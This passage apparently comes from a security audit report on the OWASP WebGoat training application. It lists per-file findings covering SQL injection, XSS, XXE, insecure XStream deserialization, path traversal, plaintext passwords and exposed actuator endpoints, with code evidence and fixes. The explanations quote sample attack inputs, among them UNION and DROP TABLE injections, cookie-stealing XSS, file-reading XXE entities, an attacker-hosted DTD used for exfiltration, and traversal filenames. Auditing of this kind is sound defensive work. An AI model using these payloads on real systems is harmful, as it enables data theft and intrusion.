- **Explanation**: The user-controlled request parameter `userid_6a` (bound at `/SqlInjectionAdvanced/attack6a`) is concatenated directly into the SQL statement and executed with `Statement.executeQuery()`. An attacker can supply input such as `Smith' union select userid,user_name,password,cookie,cookie,cookie,userid from user_system_data --` to break out of the string literal, alter the query semantics (UNION-based extraction or arbitrary WHERE logic), and dump the contents of other tables — here `user_system_data`, which contains passwords. The `unionQueryChecker` at line 65 is only used to select a success message; it does not sanitize, escape, or otherwise restrict the injected input. Impact: full read access to the database content reachable by the connection's privileges. Fix: use a `PreparedStatement` with a bound parameter instead of string concatenation.

### [LOW] Reflected SQL error details and query expose internals to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:58-59`
- **CWE**: CWE-209
- **Evidence**:
```java
return failed(this)
    .output(this.getClass().getName() + " : " + e.getMessage() + YOUR_QUERY_WAS + query)
    .build();
```
- **Explanation**: On a `SQLException` (and similarly at lines 90 and 105), the raw exception message, the fully reconstructed SQL query, and the internal class name are returned in the HTTP response to the end user. This discloses database engine details, table/column names, and application internals that facilitate further attacks (e.g., refining an injection payload). Return a generic error message to the client and log the details server-side instead.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation in query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-supplied request parameter `action_string` is concatenated directly into the SQL statement executed with `statement.executeQuery(query)`. An attacker can close the quote and inject arbitrary SQL, e.g. `action_string = "' UNION SELECT ... --"` to read arbitrary tables, or `"'; DROP TABLE access_log; --"` to destroy data (the lesson's intended goal is dropping the table via a stacked query). Since the result rows are rendered back to the user (`SqlInjectionLesson8.generateTable(results)`), this is also an exploitable data-exfiltration channel. The fix is to use a `PreparedStatement` with a bound parameter.

### [MEDIUM] Reflected XSS via unescaped exception message in output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:78-82`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
.build();
```
- **Explanation**: The raw `SQLException` message is concatenated into HTML markup that is returned as the response output. Because the exception is triggered by attacker-controlled input (the injected SQL in `action_string`), an attacker can craft an injection whose database error message contains HTML/JavaScript (HSQLDB error messages echo parts of the offending statement), causing the payload to be reflected unescaped into the victim's browser and executed. The same pattern appears at line 91 with the generic `Exception` handler. The message should be HTML-escaped (or the output rendered as text) before inclusion.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via unsanitized concatenation into PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: Although a `PreparedStatement` is used, only `Login_Count` is bound as a parameter; the `userid` request parameter (`accountName`, taken directly from the user-controlled `userid` request param at line 39) is concatenated into the query string. An attacker can supply `userid = "1 OR 1=1"` (or UNION-based payloads to exfiltrate arbitrary table data, e.g. `"0 UNION SELECT ..."`), fully controlling the SQL executed against the database. Impact: arbitrary data extraction from the `user_data` table and potentially other tables, authentication bypass within the query logic, and depending on DB privileges further database compromise. The fact that results (all rows via `results.getRow() >= 6`) and raw SQL error messages (lines 100–105) are returned to the user makes the injection trivially exploitable and also usable as an error-based oracle.

### [MEDIUM] Reflected user input rendered as HTML in responses
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:57-61`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "Could not parse: "
        + login_count
        + " to a number"
        + "<br> Your query was: "
        + queryString.replace("?", login_count))
```
- **Explanation**: The raw, unencoded `login_count` (and via concatenation the `accountName`/`userid` value embedded in `queryString`) is reflected back inside the `output` of the `AttackResult` on the parse-failure path (and again on the SQLException path at lines 102–105). The output is HTML-formatted (`<br>` tags are embedded), so if the client renders the `output` field as HTML, an attacker can craft a URL/link with `login_count=<img src=x onerror=alert(document.cookie)>` to execute script in the context of the victim's WebGoat session (reflected XSS). Note this path also bypasses the integer parsing restriction, since the XSS payload is reflected *before* any parsing succeeds.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-62`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL statement executed via `Statement.executeQuery()`. An attacker can submit e.g. `name = ' OR 1=1 --` (or a UNION SELECT payload) to bypass the authentication condition and dump arbitrary employee records, defeating the confidentiality control this endpoint is meant to enforce. Although this is an intentional lesson in a training app, the code is a live HTTP endpoint (`POST /SqlInjection/attack8`) with no parameterization; a `PreparedStatement` with bound parameters would eliminate the flaw.

### [MEDIUM] SQL Injection in access-log INSERT (second injection sink)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137-142`
- **CWE**: CWE-89
- **Evidence**:
```java
String logQuery =
    "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";

try {
  Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
  statement.executeUpdate(logQuery);
```
- **Explanation**: The `log()` method receives the attacker-influenced query string (`action`) and embeds it into an `INSERT` built by concatenation. The `replace('\'', '"')` sanitization only swaps single quotes, but since the primary query is injectable, the crafted `name`/`auth_tan` values (already containing quotes and SQL syntax) are transformed and re-executed as a second SQL statement. Depending on the database configuration, an attacker can attempt stacked/second-order queries against the `access_log` table or corrupt the log. Using `PreparedStatement` with bound parameters would fix this.

### [LOW] Reflected XSS via unescaped query results and error messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89` (also lines 66/118 via `generateTable`)
- **CWE**: CWE-79
- **Evidence**:
```java
.output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
and in `generateTable`:
```java
table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Database values returned from the injected query and raw `SQLException` messages are concatenated into HTML output without encoding. Since the query is injectable, an attacker can use a `UNION SELECT` to make the result set contain `<script>`/HTML payloads that execute in the browser of any user viewing the lesson output, or leverage database error text that reflects unsanitized input. HTML-escaping all output (e.g., via OWASP Java Encoder or Spring's `HtmlUtils.htmlEscape`) before returning it in `output` would mitigate this.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection in employee query via string concatenation
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The HTTP request parameters `name` and `auth_tan` (bound in `completed()`, line 44) are concatenated directly into a SQL statement and executed against the `employees` database (line 65). An attacker can break out of the string literal and append arbitrary SQL, e.g. sending `name = 'Smith'` and `auth_tan = "x'; UPDATE employees SET salary = 999999 WHERE auth_tan = '3SL99A'; --"`, which lets them modify data, dump table contents via UNION SELECT, or alter query logic without authentication to the record. The executed statement runs with a scrollable/updatable result set on a connection whose transaction may be committed, so injected write operations persist. The result of the injection is also reflected back to the attacker through the generated HTML table output, enabling data exfiltration. The fix is to use a `PreparedStatement` with parameter binding instead of string concatenation. (Note: this file is part of the WebGoat training application, where the flaw is intentionally present for teaching purposes — but as written, the endpoint is a genuinely exploitable SQL injection reachable via POST `/SqlInjection/attack9`.)

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [HIGH] Insecure Deserialization of Untrusted XML via XStream (RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The user-supplied `payload` request parameter is deserialized directly with a default-configured XStream instance (`xstream.fromXML(payload)`) without any security framework (no `XStream.addPermission(NoTypePermission.NONE)` / allow-list of types). XStream without type restrictions is vulnerable to the well-known deserialization gadget attacks such as CVE-2013-7285: an attacker can submit XML that instantiates arbitrary classes available on the classpath (e.g., `java.lang.ProcessBuilder` via `dynamic-proxy`/`EventHandler`-style gadgets or constructor-invoking elements), achieving remote code execution on the server. The string sanitization applied before deserialization (removing `+`, `\r`, `\n`, etc.) only normalizes whitespace/formatting and provides no protection against crafted type declarations in the XML. The code even references the original CVE in the comment at lines 49-50, confirming the gadget chain is reachable. Impact: unauthenticated (lesson endpoint) remote code execution as the application user.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unescaped user input in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
return failed(this).feedback("xss-reflected-5a-failure").output(cart.toString()).build();
```
- **Explanation**: The attacker-controlled request parameter `field1` is concatenated directly into an HTML string without any output encoding or sanitization, and the resulting string is returned in the response body of the `GET /CrossSiteScripting/attack5a` endpoint (also in the failure branch at line 89, and `field2` is never reflected but `field1` is). The `XSS_PATTERN` check only detects the specific pattern `<script>alert(...)</script>` / `<script>console.log(...)</script>` and does not encode or block arbitrary payloads — anything else (e.g., `<img src=x onerror=alert(document.cookie)>` or `<svg onload=...>`) passes through unmodified. Since the endpoint is a `@GetMapping` reachable by any authenticated session, an attacker can craft a URL containing a malicious `field1` value; when a victim opens it, the injected JavaScript executes in the victim's session context (session hijacking, credential theft, actions on behalf of the victim). Even the "success" path returns the raw payload, confirming the server never encodes the value before output. The fix is HTML entity-encoding of `field1` before insertion into the response (and using a templating engine with auto-escaping rather than string concatenation).

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) Injection – blind file read and out-of-band data exfiltration
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```
      try {
        Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an attacker-controlled, arbitrary XML document in the request body (`@RequestBody String commentStr`) and passes it to the XML parser with external entity processing enabled (the `false` flag disables the hardened/secure parsing mode used elsewhere in the application). An attacker can submit an XML payload containing a `DOCTYPE` declaration with external entities to:
  1. **Read local files**: an entity such as `<!ENTITY xxe SYSTEM "file:///XXE/<user>/secret.txt">` causes the file contents to be embedded in the parsed comment text, which is reflected back in the comment list (in-band XXE) — the code at line 80 even confirms the file contents were retrieved via `fileContentsForUser.contains(comment.getText())`.
  2. **Perform blind/out-of-band (XXE-OOB) exfiltration**: an external DTD loaded from an attacker-controlled URL (`<!DOCTYPE ... SYSTEM "http://attacker/evil.dtd">`) can exfiltrate file contents via HTTP to the attacker's server, bypassing any response-based filtering.
  3. **Trigger SSRF**: entities referencing internal `http://` URLs allow the server to make requests to internal network services.

Impact: arbitrary local file disclosure (including OS credentials such as `/etc/passwd` or application config files), SSRF against internal infrastructure, and in some configurations denial of service via entity expansion ("billion laughs"). The parser must be configured with `XMLConstants.FEATURE_SECURE_PROCESSING` / disallow-doctype-decl regardless of the lesson context.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) Injection in XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-82`
- **CWE**: CWE-611
- **Evidence**:
```java
protected Comment parseXml(String xml, boolean securityEnabled)
    throws XMLStreamException, JAXBException {
  var jc = JAXBContext.newInstance(Comment.class);
  var xif = XMLInputFactory.newInstance();

  // TODO fix me disabled for now.
  if (securityEnabled) {
    xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
    xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
  }

  var xsr = xif.createXMLStreamReader(new StringReader(xml));

  var unmarshaller = jc.createUnmarshaller();
  return (Comment) unmarshaller.unmarshal(xsr);
}
```
- **Explanation**: The XML parser is created with `XMLInputFactory.newInstance()` using default settings, and the hardening (`ACCESS_EXTERNAL_DTD` / `ACCESS_EXTERNAL_SCHEMA` set to empty) is only applied when the `securityEnabled` flag is `true` — the in-source comment even states it is "disabled for now". Any caller that passes `securityEnabled=false` (as the lesson flow does) leaves external entity resolution fully enabled. An attacker can submit a comment containing a DTD with external entities, e.g.:

  `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text></comment>`

  Since the unmarshalled `Comment` content is rendered back to the user, the file contents are disclosed directly (or exfiltrated out-of-band via `http://` entities). This allows reading arbitrary files on the server (source code, configuration files, credentials), and on Java runtimes using `file://` directory listings, enumeration of the host filesystem. It can also be leveraged for SSRF against internal network services. The protections must be applied unconditionally (and ideally DTD processing should be disabled entirely via `xif.setProperty(XMLInputFactory.SUPPORT_DTD, false)`).

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:58-61`
- **CWE**: CWE-611
- **Evidence**:
```
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
  try {
    Comment comment = comments.parseXml(commentStr, false);
    comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint accepts an attacker-controlled, raw XML request body (`@RequestBody String commentStr`) whenever the `Content-Type` header contains `application/xml`, and passes it directly to `comments.parseXml(...)` without any evidence of a hardened parser (no disabling of DTDs/external entities at the call site, and the `false` flag passed as the second argument is consistent with the permissive parsing path in this lesson). An attacker can submit an XML document containing a malicious DTD, e.g. `<!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///">]>` combined with referencing `&xxe;` inside the element parsed into `comment.getText()`. The parsed content is echoed back through the comment text and the attack result, enabling local file disclosure (e.g. reading `/etc/passwd` or `C:\Windows\win.ini` — the `checkSolution` logic even detects directory listings in the text), SSRF against internal services via `http://` entity URLs, and potential denial of service via entity-expansion ("billion laughs") payloads.

### [LOW] Verbose Exception Stack Trace Returned in HTTP Response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:65-67`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (Exception e) {
  String error = ExceptionUtils.getStackTrace(e);
  attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
}
```
- **Explanation**: The full stack trace of any exception raised while parsing the attacker-supplied XML is returned in the response body. This leaks internal implementation details (class names, file system paths, library versions, and contents of parser error messages that may include fragments of local files read during XML parsing), aiding an attacker in fingerprinting the application and refining exploitation of the XXE flaw.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) Injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
var comment = comments.parseXml(commentStr, false);
comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint accepts an arbitrary, attacker-controlled XML document (`@RequestBody String commentStr`) and parses it with external entities/DTD processing enabled (the `false` flag disables the secure/hardened parsing mode, as confirmed by the solution check comparing the parsed comment text against filesystem directory names such as `usr`, `etc`, `var`, `Windows`, `Program Files`). An attacker can POST a crafted XML document containing an external entity (e.g. `<!ENTITY xxe SYSTEM "file:///">` or an `http://` entity) and have the resolved content stored as a comment and rendered back to them, enabling arbitrary local file read, internal SSRF against services reachable from the server, and potential denial of service via entity-expansion ("billion laughs") attacks. The companion `/xxe/sampledtd` endpoint in the same class actively serves a DTD demonstrating `file:` entity resolution and exfiltration to an external landing URL, confirming external entity resolution is live on the parsing path.

### [LOW] Verbatim stack trace returned in error output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60-62`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: Any exception raised while parsing the attacker-supplied XML (e.g. a malformed entity, or an entity resolution failure) is caught and the full Java stack trace is returned in the HTTP response body. This leaks internal implementation details — class names, library versions, file system paths, and the target of failed file/network entity resolutions — which an attacker can use to fingerprint the stack and refine XXE/SSRF payloads.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path Traversal in File Upload (Arbitrary File Write/Delete)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The uploaded file's name is taken directly from the multipart request (`getOriginalFilename()`, which is fully attacker-controlled) and resolved against the user's directory without any normalization or containment check. A filename such as `../../../../etc/cron.d/pwn` or `..%2F..%2F..%2Ftmp%2Fevil.jsp` (depending on the multipart parser) causes `Path.resolve()` to escape the per-user directory. Since the endpoint writes the attacker-supplied content to that path, this yields arbitrary file write with the privileges of the application — which can escalate to remote code execution (e.g., overwriting configuration files, startup scripts, or dropping files into directories that get executed/served). Additionally, `Files.deleteIfExists()` on the same attacker-controlled path allows deleting arbitrary files writable by the application user, an availability impact that can also be used to remove application data or config files. Note that `destinationDir.mkdirs()` is called, but the resolved path is never verified to remain inside `destinationDir`.

### [LOW] Information Disclosure of Server Filesystem Path
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:68`
- **CWE**: CWE-200
- **Evidence**:
```java
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: This endpoint returns the server-side filesystem location configured via `webwolf.fileserver.location` to any caller that can reach it, with no authentication check shown in this controller (unlike `/fileupload` and `/files`, which use `Authentication`). Leaking the absolute upload path facilitates exploitation of the path-traversal write above (an attacker learns the exact base directory to traverse from) and aids in other attacks that require knowledge of the server's directory layout.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Use of NoOpPasswordEncoder — passwords stored and compared in plaintext
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-916 (and CWE-261 – Weak Encoding for Password)
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs a raw string comparison of passwords, meaning passwords are persisted in the database without any hashing (the encoder used at registration matches this one). An attacker who obtains the database (via SQL injection, backup leak, etc.) recovers every user's cleartext password, which typically grants access to other accounts of the same users (credential reuse). Spring itself marks this class as deprecated and unsafe; a strong adaptive hasher such as `BCryptPasswordEncoder` should be used.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is disabled for the whole application, including the session-authenticated state-changing endpoints (`anyRequest().authenticated()`). Since authentication relies on a session cookie (`WEBWOLFSESSION`), an attacker can host a page that silently issues POST requests (e.g., to `/files`, user profile changes, password-related flows) with the victim's session. The lack of `SameSite` cookie configuration elsewhere in this config means the cookie will be sent on cross-site requests. Impact includes performing actions as the victim without their knowledge; combined with the `NoOpPasswordEncoder` this can extend to account takeover flows.

### [MEDIUM] Unauthenticated access to user-uploaded files
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-44`
- **CWE**: CWE-284 (Improper Access Control) / CWE-538
- **Evidence**:
```java
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: All uploaded files served under `/fileupload/**` and `/files/**`, plus unauthenticated POSTs to `/files`, are accessible without any authentication. WebWolf stores all users' uploads in a shared location, so any anonymous attacker who learns or guesses a file name/URL can retrieve content other users uploaded (which may include the "password reset" emails and stolen-credential artifacts the app stores there). There is no per-user ownership check or authorization on these paths, allowing unauthenticated disclosure of other users' data.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Sensitive actuator endpoints exposed (`env`, `configprops`) with full details
- **File**: `src/main/resources/application-webgoat.properties:81-82`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` actuator endpoints are exposed over the web together with `show-details=always` for health. The `env` endpoint returns the full application configuration, including values set in this file and the environment, such as `spring.security.oauth2.client.registration.github.client-secret` (line 85) and `server.ssl.key-store-password` (line 14). Any user who can reach the application (the Docker deployment binds to `0.0.0.0` per the comment on line 46) can retrieve these secrets via `GET /WebGoat/actuator/env`, leading to credential disclosure and potentially full compromise of the OAuth client and TLS keystore.

### [LOW] Hardcoded default keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore password falls back to the hard-coded value `password` for the bundled `classpath:goatkeystore.pkcs12`. Anyone obtaining the keystore (e.g., from the distributed application package or via the exposed actuator config above) can decrypt/impersonate the server's TLS identity. When TLS is enabled, the operator who does not set `WEBGOAT_KEYSTORE_PASSWORD` silently runs with a publicly known keystore password.

### [LOW] Stack traces always included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Full Java stack traces are returned to clients in error responses for every request, regardless of the caller. Stack traces disclose internal class names, package structure, file paths, library versions, and sometimes query parameters or framework internals, which aids attackers in fingerprinting the application and identifying exploitable components.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded plaintext password in client-side code
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password for the `JWT/refresh/login` endpoint is hardcoded directly in JavaScript that is served to the browser. Any user can view the page source (or the network request) and retrieve the credential for user "Jerry", allowing them to authenticate as that user, obtain valid access/refresh tokens, and impersonate the account. Credentials must never be embedded in client-side code; authentication should be performed via user-supplied input over a server-validated flow.

### [MEDIUM] Session tokens stored in localStorage, exposing them to XSS
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both the access token and the long-lived refresh token are persisted in `localStorage`, which is accessible to any JavaScript running in the origin. Any XSS vulnerability (or malicious third-party script) can exfiltrate both tokens, letting an attacker hijack the session and, because the refresh token is also stolen, maintain access even after the access token expires. Tokens should be kept in memory or in `HttpOnly`, `Secure` cookies instead.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-Based XSS via unsanitized server response rendered with `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-182`
- **CWE**: CWE-79
- **Evidence**:
```
onErrorResponse: function (data, b, c) {
    console.error(data);
	if (data.status == 403) {
		this.renderFeedback(data.responseText);
	}
...
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},

renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: The AJAX response fields `data.feedback` and `data.output` (returned by the lesson assignment endpoints, which echo back user-submitted input such as form fields in many lessons) are inserted directly into the DOM with jQuery's `.html()`, which parses the string as HTML. No client-side sanitization is applied; additionally, `removeSlashesFromJSON()` (line 168) actively strips backslash escape sequences before rendering, further weakening any escaping done upstream. An attacker can exploit this by luring a victim into submitting an assignment form (or via CSRF, since the attack-form submission carries no CSRF token in this code path) containing a payload like `<img src=x onerror=alert(document.cookie)>`; the server reflects the payload in the `output`/`feedback` JSON field, and `renderOutput()`/`renderFeedback()` executes it in the victim's session, allowing cookie theft, session hijacking, and arbitrary actions within the WebGoat application. The same sink is reachable on the error path: `onErrorResponse` passes the raw `data.responseText` of a 403 response into `renderFeedback`, so any attacker-influenced content in an error response body is also rendered as HTML.
